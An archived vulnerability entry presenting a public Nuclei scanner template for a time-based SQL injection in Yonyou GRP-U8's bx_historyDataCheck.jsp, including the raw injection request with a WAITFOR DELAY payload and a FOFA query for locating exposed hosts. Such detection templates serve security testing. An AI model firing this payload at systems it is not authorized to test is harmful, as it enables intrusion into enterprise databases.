---
title: 'yonyou-u8-sqli: Yonyou U8 bx_historyDataCheck - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: yonyou u8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-sqli.yaml
biupoc_url: https://poc.biu.life/ti/PhE11Voj8T1sPJWTBxNF9Rh2LOPY-PRjA_kJaQLNCOLe8p8s82yrjccjJStH123K8WGSvRtFCuqjDn2-SnLj9raohdVreRdceHTvne_bdttK
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/8273
- https://www.tencentcloud.com/document/product/627/38435
- https://s4e.io/tools/yonyou-u8-grp-sql-injection-detection-scanner
- https://dev.to/sharon_42e16b8da44dabde6d/cve-alert-sql-injection-in-yonyou-grp-u8-patch-now-1kcc
- https://www.cnblogs.com/pursue-security/p/17795377.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20GRP-U8%20bx_historyDataCheck.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# yonyou-u8-sqli: Yonyou U8 bx_historyDataCheck - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PhE11Voj8T1sPJWTBxNF9Rh2LOPY-PRjA_kJaQLNCOLe8p8s82yrjccjJStH123K8WGSvRtFCuqjDn2-SnLj9raohdVreRdceHTvne_bdttK) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou u8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Yonyou U8 Grp contains a SQL injection vulnerability.

## PoC

```yaml
id: yonyou-u8-sqli

info:
  name: Yonyou U8 bx_historyDataCheck - SQL Injection
  author: xianke
  severity: high
  description: |
    Yonyou U8 Grp contains a SQL injection vulnerability.
  reference:
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-bx_historyDataChecks-sqli.yaml
    - https://github.com/MD-SEC/MDPOCS/blob/main/Yongyou_Grp_U8_bx_historyDataCheck_Sql_Poc.py
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 2
    fofa-query: icon_hash="-299520369"
  tags: time-based-sqli,yonyou,grp,sqli,vuln

flow: http(1) && http(2)


http:
  - raw:
      - |
        GET /login.jsp HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        words:
          - 'GRP-U8'
        internal: true

  - raw:
      - |
        @timeout: 20s
        POST /u8qx/bx_historyDataCheck.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        userName='%3bWAITFOR+DELAY+'0%3a0%3a5'--%26ysnd%3d%26historyFlag%3d

    matchers:
      - type: dsl
        dsl:
          - 'duration_2>=6'
          - 'contains(content_type, "text/html")'
        condition: and
# digest: 4a0a00473045022100b628182a3e76d242ec83340c2cdc2079e7d0c849dd38ebf8763225dcb180fae502205d325e6e1b40563229d436c77a5ea56f7b9ae4fc3467c4e08b5903edceec47d5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-u8-sqli-yonyou-u8-bx-historydatacheck-sql-injection.yaml`](../../pocs/2025/2025_yonyou-u8-sqli-yonyou-u8-bx-historydatacheck-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/issues/8273
- https://www.tencentcloud.com/document/product/627/38435
- https://s4e.io/tools/yonyou-u8-grp-sql-injection-detection-scanner
- https://dev.to/sharon_42e16b8da44dabde6d/cve-alert-sql-injection-in-yonyou-grp-u8-patch-now-1kcc
- https://www.cnblogs.com/pursue-security/p/17795377.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20GRP-U8%20bx_historyDataCheck.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
